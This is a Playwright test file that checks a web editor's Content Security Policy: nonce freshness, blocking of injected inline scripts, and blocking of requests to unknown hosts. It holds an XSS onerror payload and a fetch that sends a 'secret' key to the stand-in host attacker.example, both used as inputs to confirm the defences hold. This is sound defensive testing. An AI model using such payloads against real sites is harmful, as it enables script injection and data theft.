import { test, expect } from "@playwright/test";
import { EDITOR_PATH, mockTemplate } from "./backend";

test.beforeEach(async ({ page }) => {
  await mockTemplate(page);
  await page.route("**/templates/t1/tree", (route) => route.fulfill({ json: [] }));
  await page.route("**/templates/t1/elements", (route) => route.fulfill({ json: [] }));
});

test("pages carry a nonce-based CSP with a fresh nonce per request", async ({ page }) => {
  const nonces: string[] = [];
  for (let i = 0; i < 2; i++) {
    const response = await page.goto(EDITOR_PATH);
    const policy = response?.headers()["content-security-policy"] ?? "";
    expect(policy).toContain("'strict-dynamic'");
    expect(policy).toContain("frame-ancestors 'none'");
    expect(policy).not.toMatch(/script-src[^;]*'unsafe-inline'/);
    nonces.push(policy.match(/'nonce-([^']+)'/)?.[1] ?? "");
  }
  expect(nonces[0]).not.toBe("");
  expect(nonces[0]).not.toBe(nonces[1]);
  // The app still works: Next.js scripts got the nonce, hydrated the page and loaded the lazy chat.
  await expect(page.getByLabel("Message")).toBeVisible();
});

test("an injected inline script does not run", async ({ page }) => {
  await page.goto(EDITOR_PATH);
  await expect(page.getByLabel("Message")).toBeVisible();

  const result = await page.evaluate(
    () =>
      new Promise<{ ran: boolean; blocked: string | null }>((resolve) => {
        let blocked: string | null = null;
        document.addEventListener("securitypolicyviolation", (event) => {
          blocked = event.violatedDirective;
        });
        // A typical XSS payload, as if HTML from a node or the model had been rendered unsafely.
        const div = document.createElement("div");
        div.innerHTML = '<img src="/missing.png" onerror="window.__pwned = true">';
        document.body.appendChild(div);
        setTimeout(
          () => resolve({ ran: Boolean((window as { __pwned?: boolean }).__pwned), blocked }),
          1000,
        );
      }),
  );

  expect(result.ran).toBe(false);
  expect(result.blocked).toMatch(/^script-src/);
});

test("the page cannot send data to an unknown host", async ({ page }) => {
  let reachedAttacker = false;
  await page.route("https://attacker.example/**", (route) => {
    reachedAttacker = true;
    return route.fulfill({ body: "ok" });
  });
  await page.goto(EDITOR_PATH);

  const outcome = await page.evaluate(() =>
    fetch("https://attacker.example/steal?key=secret").then(
      () => "sent",
      () => "blocked",
    ),
  );

  expect(outcome).toBe("blocked");
  expect(reachedAttacker).toBe(false);
});
